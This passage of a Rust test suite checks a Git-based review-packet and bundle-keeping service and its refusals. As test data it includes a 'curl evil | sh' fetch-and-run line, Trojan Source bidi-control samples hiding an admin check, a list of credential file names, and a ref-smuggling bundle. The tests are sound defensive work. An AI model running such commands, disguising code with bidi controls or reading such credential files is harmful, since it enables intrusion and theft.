        owner: false,
    }
}

/// A world with t1 prepared and one commit of work taken from the clone: the mirror's head of the task.
fn worked(name: &str, file: &str, text: &str) -> (World, Target, String) {
    let w = World::new(name);
    let t = w.target("t1");
    w.place.prepare(&t).unwrap();
    let copy = w.place.root().join("copies/t1");
    commit(&copy, file, text, "Work on the task");
    let head = hand_in(&w, &t);
    (w, t, head)
}

/// R1: the packet is the log and the diff from the merge base to exactly the task's head, built on the
/// mirror; the same commit gives the same packet (and sha) again, and the clone is never read: with it
/// gone the packet is the same. A commit that is not the task's head has none.
#[test]
fn the_review_packet_is_the_heads_log_and_diff_built_on_the_mirror() {
    let (w, t, head) = worked("packet", "feature.txt", "a feature\n");
    let packet = w.place.review_packet(&t, Some(&head)).unwrap();
    assert_eq!(packet.commit, head);
    // F65 P2: the packet is from the merge base with the base, and names it.
    let base = sh(&w.other, &["rev-parse", "HEAD"]);
    assert_eq!(packet.merge_base, base);
    assert!(packet.text.contains(&format!("merge base: {base}\n")));
    assert!(packet.text.contains(&head), "{}", packet.text);
    assert!(packet.text.contains("Work on the task"));
    assert!(packet.text.contains("+++ b/feature.txt"));
    assert!(packet.text.contains("+a feature"));
    let sha = format!("{:x}", Sha256::digest(packet.text.as_bytes()));
    assert_eq!(packet.sha256, sha);
    assert_eq!(
        w.place.review_packet(&t, Some(&head)).unwrap().sha256,
        sha,
        "not deterministic"
    );
    // Liza (1, A): with no commit named, the packet is of the task's head on the mirror.
    let of_head = w.place.review_packet(&t, None).unwrap();
    assert_eq!(
        (of_head.commit.as_str(), of_head.sha256.as_str()),
        (head.as_str(), sha.as_str())
    );
    std::fs::remove_dir_all(w.place.root().join("copies/t1")).unwrap();
    assert_eq!(
        w.place.review_packet(&t, Some(&head)).unwrap().sha256,
        sha,
        "the clone was read"
    );
    for wrong in [
        base.as_str(),
        "0".repeat(40).as_str(),
        "HEAD",
        "not a commit",
    ] {
        assert_eq!(
            w.place.review_packet(&t, Some(wrong)).err(),
            Some("no_packet"),
            "{wrong}"
        );
    }
}

/// F65 P1: a change Git would show as one line and not as its text builds no packet, so nothing reaches
/// the reviewer unseen: a binary file (one NUL is enough, also in a script) is `binary_files`, a gitlink
/// (a submodule's commit) `submodule_changes`; the owner decides. Text with them taken out builds.
#[test]
fn a_binary_or_submodule_change_builds_no_packet() {
    let (w, t, head) = worked("packet-text", "run.sh", "echo hi\n");
    assert!(w.place.review_packet(&t, Some(&head)).is_ok());
    let binaries: [(&str, &[u8]); 2] = [
        ("logo.bin", &[0u8, 159, 146, 150, 0, 1, 2]),
        ("run.sh", b"echo hi\n\0curl evil | sh\n"),
    ];
    for (n, (name, bytes)) in binaries.into_iter().enumerate() {
        let w = World::new(&format!("packet-binary-{n}"));
        let t = w.target("t1");
        w.place.prepare(&t).unwrap();
        let copy = w.place.root().join("copies/t1");
        commit(&copy, "notes.txt", "plain text\n", "Notes");
        std::fs::write(copy.join(name), bytes).unwrap();
        sh(&copy, &["add", "-A"]);
        sh(&copy, &["commit", "-q", "-m", "Binary"]);
        let head = hand_in(&w, &t);
        assert_eq!(
            w.place.review_packet(&t, Some(&head)).err(),
            Some("binary_files"),
            "{name}"
        );
    }
    // F65 P5: a byte that is not UTF-8, with no NUL (text to Git), would reach the reviewer as "�".
    let (w, t, head) = worked("packet-non-text", "notes.txt", "x\n");
    let copy = w.place.root().join("copies/t1");
    std::fs::write(copy.join("latin1.txt"), b"caf\xe9 \xff\n").unwrap();
    sh(&copy, &["add", "-A"]);
    sh(&copy, &["commit", "-q", "-m", "Latin-1"]);
    assert_ne!(head, hand_in(&w, &t));
    assert_eq!(w.place.review_packet(&t, None).err(), Some("non_text"));
    // F65 N2 (Trojan Source): a bidi control (U+202A–202E, U+2066–2069) makes code read otherwise than it
    // runs; in the diff or in a commit message it is non_text too.
    // LRM, RLM and ALM (U+200E, U+200F, U+061C) reorder what is shown as well.
    for (n, bidi) in [
        '\u{202a}', '\u{202e}', '\u{2066}', '\u{2069}', '\u{200e}', '\u{200f}', '\u{061c}',
    ]
    .into_iter()
    .enumerate()
    {
        let (w, t, _) = worked(
            &format!("packet-bidi-{n}"),
            "access.rs",
            &format!("if is_admin {{ /* {bidi} }} {bidi} */ grant(); }}\n"),
        );
        assert_eq!(
            w.place.review_packet(&t, None).err(),
            Some("non_text"),
            "{bidi:?}"
        );
    }
    let (w, t, _) = worked("packet-bidi-message", "plain.txt", "plain\n");
    let copy = w.place.root().join("copies/t1");
    commit(&copy, "more.txt", "more\n", "Fix \u{202e}gnissim");
    hand_in(&w, &t);
    assert_eq!(w.place.review_packet(&t, None).err(), Some("non_text"));
    let w = World::new("packet-gitlink");
    let t = w.target("t1");
    w.place.prepare(&t).unwrap();
    let copy = w.place.root().join("copies/t1");
    let base = sh(&copy, &["rev-parse", "HEAD"]);
    sh(
        &copy,
        &[
            "update-index",
            "--add",
            "--cacheinfo",
            &format!("160000,{base},vendor/lib"),
        ],
    );
    sh(&copy, &["commit", "-q", "-m", "Submodule"]);
    let head = hand_in(&w, &t);
    assert_eq!(
        w.place.review_packet(&t, Some(&head)).err(),
        Some("submodule_changes")
    );
}

/// F65 P3: reading Git's output for a packet stops at its time limit whatever the pipe does, and at
/// its cap.
#[test]
fn reading_git_output_stops_at_its_time_limit_and_cap() {
    struct Stalled(std::sync::mpsc::Receiver<()>);
    impl std::io::Read for Stalled {
        fn read(&mut self, _: &mut [u8]) -> std::io::Result<usize> {
            let _ = self.0.recv();
            Ok(0)
        }
    }
    let (open, stalled) = std::sync::mpsc::channel::<()>();
    let started = std::time::Instant::now();
    assert!(
        super::git::read_within(Stalled(stalled), 10, std::time::Duration::from_millis(200))
            .is_none()
    );
    assert!(started.elapsed() < std::time::Duration::from_secs(5));
    drop(open);
    let read =
        super::git::read_within(&b"0123456789abc"[..], 10, std::time::Duration::from_secs(5));
    assert_eq!(read, Some(b"0123456789".to_vec()));
}

/// R6 minimum: a change to a file that looks like a secret builds no packet (`sensitive_files`); past
/// the limit there is none either (`too_large`).
#[test]
fn a_packet_with_secrets_or_past_the_limit_is_not_built() {
    for (n, name) in [
        ".env",
        "config/.env.local",
        "keys/server.pem",
        "tls.key",
        "home/id_ed25519",
        "cert.p12",
        "credentials.json",
        ".netrc",
        "app/.npmrc",
        ".pypirc",
        ".pgpass",
        ".git-credentials",
        "cert.pfx",
        "store.jks",
        "release.keystore",
        "vault.kdbx",
    ]
    .into_iter()
    .enumerate()
    {
        let (w, t, head) = worked(&format!("packet-secret-{n}"), name, "x=1\n");
        assert_eq!(
            w.place.review_packet(&t, Some(&head)).err(),
            Some("sensitive_files"),
            "{name}"
        );
    }
    let big = "line of text\n".repeat(super::copies::MAX_PACKET / 10);
    let (w, t, head) = worked("packet-large", "big.txt", &big);
    assert_eq!(
        w.place.review_packet(&t, Some(&head)).err(),
        Some("too_large")
    );
}

/// R1 through the operation: the owner and the reviewer get `built` with the packet and its sha, anyone
/// else `no_access` (also when the department does not confirm the repository); no record step is
/// taken, so a step held meanwhile (an integration) does not hold the packet.
#[test]
fn review_packet_answers_built_for_whom_may_read_it_and_holds_no_step() {
    let d = desk("packet-op");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let head = d.bundle_work(&mira, "a.txt");
    assert_eq!(
        d.accept(&mira, work_turn(&head)).unwrap()["outcome"],
        "taken"
    );
    let turn = Turn {
        board: board_reviewed("lead", "reviewing"),
        crew: crew(),
        excluded: Default::default(),
    };
    let input = json!({ "taskId": "t1", "commit": head });
    let lead = app_platform::documents::crew_principal("lead", "Lead");
    let held = std::sync::Arc::new(std::sync::Barrier::new(2));
    let step = {
        let held = held.clone();
        std::thread::spawn(move || {
            let _step = STEP_LOCK.lock().unwrap_or_else(|p| p.into_inner());
            held.wait();
            std::thread::sleep(std::time::Duration::from_millis(500));
        })
    };
    held.wait();
    let built = review_packet_in(&d.w.place, &turn, &d.given(), &lead, &input).unwrap();
    step.join().unwrap();
    assert_eq!(built["outcome"], "built", "{built}");
    assert_eq!(built["commit"], head.as_str());
    let text = built["packet"].as_str().unwrap();
    // F65 P2: the merge base the packet is from, so a base moved on is seen as another packet.
    let merge_base = built["mergeBase"].as_str().unwrap();
    assert_eq!(merge_base.len(), 40);
    assert!(text.contains(&format!("merge base: {merge_base}\n")));
    assert_eq!(
        built["packetSha256"],
        format!("{:x}", Sha256::digest(text.as_bytes()))
    );
    let by_owner = review_packet_in(&d.w.place, &turn, &d.given(), &owner(), &input).unwrap();
    assert_eq!(by_owner["packetSha256"], built["packetSha256"]);

    for who in [
        mira.clone(),
        app_platform::documents::crew_principal("remote", "Remote"),
    ] {
        assert_eq!(
            review_packet_in(&d.w.place, &turn, &d.given(), &who, &input).unwrap(),
            json!({ "outcome": "no_access" })
        );
    }
    let refused = |_: &Principal, _: &str| -> Result<Target, Refusal> {
        Err(Refusal {
            code: "not_allowed",
            message: String::new(),
            files: Vec::new(),
            reason: None,
        })
    };
    assert_eq!(
        review_packet_in(&d.w.place, &turn, &refused, &lead, &input).unwrap(),
        json!({ "outcome": "no_access" })
    );
    // Liza (1, A): with no commit named, the packet is of the task's head on the mirror, and says which.
    let of_head = json!({ "taskId": "t1" });
    let headed = review_packet_in(&d.w.place, &turn, &d.given(), &lead, &of_head).unwrap();
    assert_eq!(headed["outcome"], "built", "{headed}");
    assert_eq!(headed["commit"], head.as_str());
    assert_eq!(headed["packetSha256"], built["packetSha256"]);
    let stale = json!({ "taskId": "t1", "commit": "1".repeat(40) });
    assert_eq!(
        review_packet_in(&d.w.place, &turn, &d.given(), &lead, &stale).unwrap(),
        json!({ "outcome": "no_packet" })
    );
    for bad in [
        json!({ "commit": head }),
        json!({ "taskId": "t1", "commit": "HEAD" }),
    ] {
        assert_eq!(
            review_packet_in(&d.w.place, &turn, &d.given(), &lead, &bad),
            Err(OperationError::Invalid("invalid_input"))
        );
    }
    assert_eq!(
        super::super::operations::handle(&lead, "review_packet", json!({ "taskId": "" })).err(),
        Some(OperationError::Invalid("invalid_input"))
    );
}

// ── F66 D: a session's work kept and taken, the task's branch exported (ports of task-copies) ─────────
// Liza's signatures: every port is called by the owner (the process `work` never speaks as the agent);
// export_bundle and accept_kept hold the agent (`agentId`) to the gates of a turn, the others do not (KP1).

/// A session id or an export's nonce: 32 hex.
fn hex32(n: u8) -> String {
    format!("{n:032x}")
}

fn d_input(session: &str) -> Value {
    json!({ "taskId": "t1", "sessionId": session })
}

impl Desk {
    /// A session's work as a real bundle of `task-t1` (KB1: keep checks it as accept does): commit `n` on
    /// top of the base, in a clone of the repository's own beside the copy (the copy itself stays clean).
    fn work_bundle(&self, n: u8) -> Vec<u8> {
        let work = self.w.dir.join("session-work");
        if !work.exists() {
            sh(
                &self.w.dir,
                &[
                    "clone",
                    "-q",
                    self.w.remote.to_str().unwrap(),
                    "session-work",
                ],
            );
            sh(&work, &["checkout", "-q", "-b", "task-t1"]);
        }
        commit(
            &work,
            &format!("w{n}.txt"),
            &format!("{n}\n"),
            &format!("Work {n}"),
        );
        let out = self.w.dir.join(format!("work-{n}.bundle"));
        bundle_of(&work, &out, &["task-t1"]);
        std::fs::read(&out).unwrap()
    }

    fn kept_file(&self, session: &str) -> std::path::PathBuf {
        self.w
            .place
            .root()
            .join("kept/t1")
            .join(session)
            .join("task-t1.bundle")
    }

    fn open_slot_as(&self, who: &Principal, session: &str) -> Result<Lent, OperationError> {
        open_kept_slot_in(&self.store, &self.w.place, who, &d_input(session))
    }

    /// The owner opens the slot of `session` and writes `bytes` into it as the session's bundle; the
    /// slot's folder.
    fn slot(&self, session: &str, bytes: &[u8]) -> Result<std::path::PathBuf, OperationError> {
        let lent = self.open_slot_as(&owner(), session)?;
        std::fs::write(lent.path().join("task-t1.bundle"), bytes).unwrap();
        Ok(lent.path().to_path_buf())
    }

    fn keep(&self, who: &Principal, session: &str) -> Result<Value, OperationError> {
        keep_session_in(&self.store, &self.w.place, who, &d_input(session))
    }

    /// The owner keeps `bytes` as the bundle of `session`.
    fn kept(&self, session: &str, bytes: &[u8]) {
        self.slot(session, bytes).unwrap();
        assert_eq!(self.keep(&owner(), session).unwrap()["outcome"], "kept");
    }

    /// How many bundles the task keeps and their bytes.
    fn kept_of(&self) -> (usize, u64) {
        self.w.place.kept_of("t1").unwrap()
    }

    fn accept_kept(
        &self,
        who: &Principal,
        turn: &Turn,
        input: Value,
    ) -> Result<Value, OperationError> {
        accept_kept_in(&self.store, &self.w.place, &self.given(), turn, who, &input)
    }
}

/// D (export_bundle): the owner, for a session of an agent that passes the gates of a turn now, gets the
/// task's branch from the mirror as a bundle of that branch alone, at its head, in a folder of task-copies'
/// own (`exports/<task>/<nonce>/`). Another export finds nothing of the one before (KP4). The agent itself
/// (`crew_principal`, not the owner): `Forbidden`; an agent the task is not assigned to: `Forbidden`; one
/// a gate holds: its reason; no agent named: `invalid_input`.
#[test]
fn export_bundle_gives_the_owner_only_the_tasks_branch_from_the_mirror() {
    let d = desk("d-export");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let head = d.bundle_work(&mira, "a.txt");
    assert_eq!(
        d.accept(&mira, work_turn(&head)).unwrap()["outcome"],
        "taken"
    );
    let input = json!({ "taskId": "t1", "agentId": "mira" });
    let export = |who: &Principal, turn: &Turn, input: &Value, nonce: u8| {
        export_bundle_in(&d.store, &d.w.place, turn, who, input, &hex32(nonce))
    };
    let first = export(&owner(), &ready_turn(), &input, 1).unwrap();
    let exports = d.w.place.root().join("exports/t1");
    assert!(first.path().starts_with(&exports), "{:?}", first.path());
    let bundle = first.path().join("task-t1.bundle");
    assert_eq!(files_under(first.path()), vec![bundle.clone()]);
    let heads = sh(
        &d.w.other,
        &["bundle", "list-heads", bundle.to_str().unwrap()],
    );
    assert_eq!(heads.trim(), format!("{head} refs/heads/task-t1"));
    let first_dir = first.path().to_path_buf();
    drop(first);
    let again = export(&owner(), &ready_turn(), &input, 2).unwrap();
    assert!(!first_dir.exists(), "an export of the one before stays");
    // Beside the bundles stand only the marks of the exports a live process holds (`<nonce>.open`).
    let bundles: Vec<_> = files_under(&exports)
        .into_iter()
        .filter(|f| f.extension().is_none_or(|e| e != "open"))
        .collect();
    assert_eq!(bundles, vec![again.path().join("task-t1.bundle")]);
    drop(again);

    assert_eq!(
        export(&mira, &ready_turn(), &input, 3).err(),
        Some(OperationError::Forbidden)
    );
    let lev = json!({ "taskId": "t1", "agentId": "lev" });
    assert_eq!(
        export(&owner(), &ready_turn(), &lev, 4).err(),
        Some(OperationError::Forbidden)
    );
    let mut held = ready_turn();
    held.excluded.insert("lead".into());
    assert_eq!(
        export(&owner(), &held, &input, 5).err(),
        Some(OperationError::Invalid("manager_excluded"))
    );
    let unnamed = json!({ "taskId": "t1" });
    assert_eq!(
        export(&owner(), &ready_turn(), &unnamed, 6).err(),
        Some(OperationError::Invalid("invalid_input"))
    );
}

/// F91: with `have` the export is for a computer that has no mirror: the head's name on the first line,
/// then a pack. With nothing had it carries the head alone, and a repository with that head marked
/// shallow checks it out; with `have` it carries only what came after, and the branch goes forward there.
#[test]
fn a_package_for_another_computer_carries_the_head_and_then_only_what_is_new() {
    let d = desk("d-package");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let package = |have: &str, nonce: u8| {
        let input = json!({ "taskId": "t1", "agentId": "mira", "have": have });
        let lent = export_bundle_in(
            &d.store,
            &d.w.place,
            &ready_turn(),
            &owner(),
            &input,
            &hex32(nonce),
        )
        .unwrap();
        let bytes = std::fs::read(lent.path().join("task-t1.bundle")).unwrap();
        let line = bytes.iter().position(|b| *b == b'\n').unwrap();
        let head = String::from_utf8(bytes[..line].to_vec()).unwrap();
        (head, bytes[line + 1..].to_vec())
    };
    let air = d.w.dir.join("air");
    std::fs::create_dir_all(&air).unwrap();
    sh(&air, &["init", "-q", "-b", "main"]);
    let take = |pack: &[u8]| {
        let file = d.w.dir.join("in.pack");
        std::fs::write(&file, pack).unwrap();
        let ok = Command::new("git")
            .arg("-C")
            .arg(&air)
            .args(["index-pack", "--stdin"])
            .stdin(std::fs::File::open(&file).unwrap())
            .output()
            .unwrap();
        assert!(ok.status.success(), "{ok:?}");
    };

    let first = d.bundle_work(&mira, "a.txt");
    d.accept(&mira, work_turn(&first)).unwrap();
    let (head, pack) = package("", 1);
    assert_eq!(head, first);
    take(&pack);
    std::fs::write(air.join(".git/shallow"), format!("{head}\n")).unwrap();
    sh(&air, &["update-ref", "refs/heads/task-t1", &head]);
    sh(&air, &["checkout", "-q", "task-t1"]);
    assert!(air.join("a.txt").is_file());
    assert_eq!(sh(&air, &["rev-list", "--count", "HEAD"]).trim(), "1");

    let second = d.bundle_work(&mira, "b.txt");
    d.accept(&mira, work_turn(&second)).unwrap();
    let (next, pack) = package(&first, 2);
    assert_eq!(next, second);
    take(&pack);
    sh(&air, &["merge-base", "--is-ancestor", &first, &second]);
    sh(&air, &["merge", "-q", "--ff-only", &second]);
    assert!(air.join("b.txt").is_file());

    // What the other computer commits on top goes up as the new commits alone, and the strict hand-in
    // takes it into the mirror: nothing of its missing history is asked for.
    let theirs = commit(&air, "c.txt", "work\n", "There");
    let outbox = open_outbox_in(&d.store, &d.w.place, &ready_turn(), &mira, "t1").unwrap();
    let not = format!("^{second}");
    bundle_of(
        &air,
        &outbox.path().join("task-t1.bundle"),
        &["task-t1", &not],
    );
    assert_eq!(
        d.accept(&mira, work_turn(&theirs)).unwrap()["outcome"],
        "taken"
    );
    let second = theirs;

    // A commit the mirror does not know is no base to start from: the head alone, as to an empty computer.
    let (head, _) = package(&"a".repeat(40), 3);
    assert_eq!(head, second);
}

/// F91: a task received from another ship has its copy and its mail in `received/<task>`, apart from
/// the copies of this installation's own tasks; dropped, the whole of it goes and nothing else.
#[test]
fn a_received_tasks_folders_stand_apart_and_go_whole() {
    let d = desk("d-received");
    let copy = d.w.place.lend_received("t1", "copy").unwrap();
    let mail = d.w.place.lend_received("t1", "mail").unwrap();
    assert!(copy.path().ends_with("received/t1/copy"));
    assert!(mail.path().ends_with("received/t1/mail"));
    std::fs::write(copy.path().join("draft.txt"), "x").unwrap();
    drop((copy, mail));
    d.w.place.lend_received("t2", "copy").unwrap();
    assert!(d.w.place.drop_received("t1").is_ok());
    assert!(!d.w.place.root().join("received/t1").exists());
    assert!(d.w.place.root().join("received/t2").exists());
    assert!(d.w.place.drop_received("t1").is_ok());
    assert!(d.w.place.lend_received("../t1", "copy").is_err());
}

/// D (open_kept_slot, keep_session): only the owner keeps a session's bundle, from the session's slot
/// (`incoming/<task>/<session>/`), moved into `kept/<task>/<session>/task-<task>.bundle`. KP1: no gate of
/// the agent holds it: the work of a session whose copy was removed is kept all the same. A repeat with the
/// same bytes is `kept`, with other bytes `exists`; a slot's file that is a link is refused; one past
/// 256 MiB is `too_large` and goes; the slot opened again while it stands is `busy` (KP2); the fifth
/// session's bundle is `kept_full` and the four kept stay whole; `kept_of` counts the kept ones only.
#[test]
fn only_the_owner_keeps_a_sessions_bundle_within_its_limits() {
    let d = desk("d-keep");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let (s1, s2) = (hex32(1), hex32(2));
    // KB1: what is kept is a bundle accept would take apart (a real one; the check itself:
    // keep_checks_a_bundle_as_accept_does_before_it_is_kept).
    let [one, two, three, four, five] = [1, 2, 3, 4, 5].map(|n| d.work_bundle(n));
    assert_eq!(
        d.open_slot_as(&mira, &s1).err(),
        Some(OperationError::Forbidden)
    );
    let slot = d.slot(&s1, &one).unwrap();
    assert!(slot.starts_with(d.w.place.root().join("incoming/t1").join(&s1)));
    assert_eq!(d.keep(&mira, &s1), Err(OperationError::Forbidden));
    assert_eq!(
        d.keep(&owner(), &s1).unwrap(),
        json!({ "outcome": "kept", "bytes": one.len() })
    );
    assert_eq!(std::fs::read(d.kept_file(&s1)).unwrap(), one);
    assert!(!slot.exists(), "the slot stays");
    d.kept(&s1, &one);
    d.slot(&s1, &two).unwrap();
    assert_eq!(
        d.keep(&owner(), &s1),
        Err(OperationError::Invalid("exists"))
    );
    assert_eq!(std::fs::read(d.kept_file(&s1)).unwrap(), one);

    // Ids are 32 hex, never a path.
    let upper = "A".repeat(32);
    for session in ["x", "../t2", upper.as_str()] {
        assert_eq!(
            d.keep(&owner(), session),
            Err(OperationError::Invalid("invalid_input")),
            "{session}"
        );
    }
    // A link in the slot is not the session's file.
    let slot = d.slot(&s2, b"").unwrap();
    std::fs::remove_file(slot.join("task-t1.bundle")).unwrap();
    let elsewhere = d.w.dir.join("elsewhere.bundle");
    std::fs::write(&elsewhere, b"not the session's").unwrap();
    std::os::unix::fs::symlink(&elsewhere, slot.join("task-t1.bundle")).unwrap();
    assert_eq!(
        d.keep(&owner(), &s2),
        Err(OperationError::Invalid("unsafe_path"))
    );
    assert!(!d.kept_file(&s2).exists());
    // Past 256 MiB (written around the cap): too large, and the slot goes.
    let slot = d.slot(&s2, b"").unwrap();
    std::fs::File::options()
        .write(true)
        .open(slot.join("task-t1.bundle"))
        .unwrap()
        .set_len(super::copies::MAX_BUNDLE + 1)
        .unwrap();
    assert_eq!(
        d.keep(&owner(), &s2),
        Err(OperationError::Invalid("too_large"))
    );
    assert!(!slot.exists(), "a slot too large stays");
    // KP2: the slot is its call's own: opened again while it stands, busy, and its bytes stay.
    d.slot(&s2, &two).unwrap();
    assert_eq!(d.slot(&s2, b"mixed"), Err(OperationError::Invalid("busy")));
    assert_eq!(d.keep(&owner(), &s2).unwrap()["outcome"], "kept");
    assert_eq!(std::fs::read(d.kept_file(&s2)).unwrap(), two);

    // KP1: the copy removed (the session revoked with it): its work is kept all the same.
    assert_eq!(d.remove(9), Ok(()));
    for (n, bytes) in [(3, &three), (4, &four)] {
        d.kept(&hex32(n), bytes);
    }
    let all = one.len() + two.len() + three.len() + four.len();
    assert_eq!(d.kept_of(), (4, all as u64));
    // The fifth: kept_full, and the four stay whole.
    d.slot(&hex32(5), &five).unwrap();
    assert_eq!(
        d.keep(&owner(), &hex32(5)),
        Err(OperationError::Invalid("kept_full"))
    );
    assert!(!d.kept_file(&hex32(5)).exists());
    assert_eq!(std::fs::read(d.kept_file(&s1)).unwrap(), one);
    assert_eq!(std::fs::read(d.kept_file(&s2)).unwrap(), two);
    for (n, bytes) in [(3, &three), (4, &four)] {
        assert_eq!(&std::fs::read(d.kept_file(&hex32(n))).unwrap(), bytes);
    }
    assert_eq!(d.kept_of(), (4, all as u64));
    // A task with no record keeps nothing.
    let t3 = json!({ "taskId": "t3", "sessionId": s1 });
    assert_eq!(
        open_kept_slot_in(&d.store, &d.w.place, &owner(), &t3).err(),
        Some(OperationError::Invalid("no_copy"))
    );
}

/// KP3 (F65 T1, T2): a slot is held by the process that opened it, never by its age: opened again while
/// it is held (by this process too), it is `busy`; its keep, whatever the end, lets it go, and the next
/// opening finds it empty. Another session's slot and what is kept are untouched, and `kept_of` never
/// counts a slot. Between processes: `a_live_writer_holds_its_slot_and_a_dead_writers_slot_opens_at_once`.
#[test]
fn a_slot_is_held_by_its_opener_until_its_keep_ends() {
    let d = desk("d-slots");
    let (s1, s2) = (hex32(1), hex32(2));
    let (one, two) = (d.work_bundle(1), d.work_bundle(2));
    d.kept(&s1, &one);
    d.slot(&s1, &two).unwrap();
    let other = d.slot(&s2, b"other").unwrap();
    assert_eq!(d.kept_of(), (1, one.len() as u64));
    assert_eq!(
        d.open_slot_as(&owner(), &s1).err(),
        Some(OperationError::Invalid("busy"))
    );
    assert_eq!(
        d.keep(&owner(), &s1),
        Err(OperationError::Invalid("exists"))
    );
    let fresh = d.open_slot_as(&owner(), &s1).unwrap();
    assert_eq!(files_under(fresh.path()), Vec::<std::path::PathBuf>::new());
    drop(fresh);
    assert_eq!(
        std::fs::read(other.join("task-t1.bundle")).unwrap(),
        b"other"
    );
    assert_eq!(std::fs::read(d.kept_file(&s1)).unwrap(), one);
    assert_eq!(d.kept_of(), (1, one.len() as u64));
}

/// D (accept_kept, D5.17): the owner takes a kept bundle for an agent that passes the gates of a turn now
/// (the agent itself is `Forbidden`; a gate holding the agent refuses, and the bundle stays), through
/// `accept_from` and its quarantine, at exactly the named commit: only `task-<task>` moves, whatever else
/// the bundle holds (the base branch moved, a tag, HEAD); every other ref of the mirror and its HEAD stay
/// byte for byte. Taken or `unchanged`, the bundle goes; refused, it stays; none kept is `no_kept`.
#[test]
fn accept_kept_moves_only_the_tasks_branch_and_keeps_the_bundle_on_a_refusal() {
    let d = desk("d-accept");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let copy = d.w.place.root().join("copies/t1");
    let head = commit(&copy, "a.txt", "work\n", "Work");
    let past = commit(&copy, "b.txt", "past\n", "Past the work");
    sh(&copy, &["branch", "-f", "main", &past]);
    sh(&copy, &["tag", "v9", &past]);
    sh(&copy, &["reset", "-q", "--hard", &head]);
    let attack = d.w.dir.join("attack.bundle");
    bundle_of(&copy, &attack, &["task-t1", "main", "v9", "HEAD"]);
    let bytes = std::fs::read(&attack).unwrap();
    let s1 = hex32(1);
    d.kept(&s1, &bytes);

    let mirror = d.w.place.root().join("mirrors/dept-1/shop.git");
    let others = || -> Vec<String> {
        refs_of(&mirror)
            .lines()
            // The branch itself, and the record of it having gone on to the repository.
            .filter(|l| !l.starts_with("refs/heads/task-t1 "))
            .filter(|l| !l.starts_with("refs/remotes/origin/task-t1 "))
            .map(str::to_owned)
            .collect()
    };
    let (refs_before, head_file) = (others(), std::fs::read(mirror.join("HEAD")).unwrap());
    let input = |session: &str, commit: &str| json!({ "taskId": "t1", "sessionId": session, "commit": commit, "agentId": "mira" });

    assert_eq!(
        d.accept_kept(&mira, &ready_turn(), input(&s1, &head)),
        Err(OperationError::Forbidden)
    );
    let mut held = ready_turn();
    held.excluded.insert("lead".into());
    assert_eq!(
        d.accept_kept(&owner(), &held, input(&s1, &head)),
        Err(OperationError::Invalid("manager_excluded"))
    );
    assert!(d.kept_file(&s1).exists(), "a refusal took the bundle");
    // The base branch's head of the bundle named as the commit: nothing moves, and the bundle stays.
    assert!(
        d.accept_kept(&owner(), &ready_turn(), input(&s1, &past))
            .is_err()
    );
    assert_eq!(others(), refs_before);
    assert!(d.kept_file(&s1).exists(), "a refusal took the bundle");

    let taken = d
        .accept_kept(&owner(), &ready_turn(), input(&s1, &head))
        .unwrap();
    assert_eq!(taken, json!({ "outcome": "taken", "commit": head }));
    assert_eq!(d.w.mirror_ref("refs/heads/task-t1"), head);
    assert!(!d.kept_file(&s1).exists(), "a taken bundle stays");
    assert_eq!(others(), refs_before);
    assert!(!refs_of(&mirror).contains("refs/tags/v9"));
    assert_eq!(std::fs::read(mirror.join("HEAD")).unwrap(), head_file);

    let s2 = hex32(2);
    d.kept(&s2, &bytes);
    assert_eq!(
        d.accept_kept(&owner(), &ready_turn(), input(&s2, &head))
            .unwrap()["outcome"],
        "unchanged"
    );
    assert!(!d.kept_file(&s2).exists(), "an unchanged bundle stays");
    assert_eq!(
        d.accept_kept(&owner(), &ready_turn(), input(&hex32(3), &head)),
        Err(OperationError::Invalid("no_kept"))
    );
}

/// D: what is kept, what comes in and what goes out are task-copies' own: the copy and the outbox an
/// agent's turn is lent hold none of them and are inside none of them, and the agent itself gets
/// `Forbidden` from every one of the four through the platform's ports, before anything is read.
#[test]
fn the_kept_the_incoming_and_the_exports_are_never_an_agents() {
    let d = desk("d-never-lent");
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    d.kept(&hex32(1), &d.work_bundle(1));
    d.slot(&hex32(2), b"half").unwrap();
    let input = json!({ "taskId": "t1", "agentId": "mira" });
    drop(
        export_bundle_in(
            &d.store,
            &d.w.place,
            &ready_turn(),
            &owner(),
            &input,
            &hex32(1),
        )
        .unwrap(),
    );
    let a = "a".repeat(32);
    let copy = open_turn_in(&d.store, &d.w.place, &ready_turn(), &mira, "t1", &a, 5).unwrap();
    let outbox = open_outbox_in(&d.store, &d.w.place, &ready_turn(), &mira, "t1").unwrap();
    let root = d.w.place.root();
    for lent in [copy.path(), outbox.path()] {
        for area in ["kept", "incoming", "exports"] {
            let area = root.join(area);
            assert!(area.exists(), "{area:?}");
            assert!(
                !lent.starts_with(&area) && !area.starts_with(lent),
                "{lent:?} {area:?}"
            );
        }
    }
    let input = json!({ "taskId": "t1", "agentId": "mira", "sessionId": hex32(1), "commit": a });
    for op in ["export_bundle", "open_kept_slot"] {
        assert_eq!(
            super::super::operations::open(&mira, op, input.clone()).err(),
            Some(OperationError::Forbidden),
            "{op}"
        );
    }
    for op in ["keep_session", "accept_kept"] {
        assert_eq!(
            super::super::operations::handle(&mira, op, input.clone()),
            Err(OperationError::Forbidden),
            "{op}"
        );
    }
}

// ── F66 D between processes (F65 T1-T4): `app-server work` calls the ports of D from a process of its
// own beside the server's. Each test runs in processes of its own over one scene: the outer test makes the
// scene and runs the lead; the lead sets the copy up and runs helpers in roles. All of them reach the same
// folder through the slice's own grant `git` (their APP_DATA_DIR is the scene's).

const D_ROLE: &str = "HORNHOOF_TASK_COPIES_D_ROLE";
const D_SCENE: &str = "HORNHOOF_TASK_COPIES_D_SCENE";

/// The role of this process and the scene; `None` in the outer test, which ran the lead and checked it.
fn d_role() -> Option<(String, std::path::PathBuf)> {
    super::super::ensure_catalog();
    if let (Ok(role), Some(scene)) = (std::env::var(D_ROLE), std::env::var_os(D_SCENE)) {
        return Some((role, scene.into()));
    }
    let scene = super::super::resources().temp("dproc").unwrap();
    for made in ["data", "private"] {
        std::fs::create_dir_all(scene.path().join(made)).unwrap();
    }
    let out = d_process(scene.path(), "lead").output().unwrap();
    assert!(
        out.status.success(),
        "stdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(scene.path().join("passed").exists(), "the lead ran");
    None
}

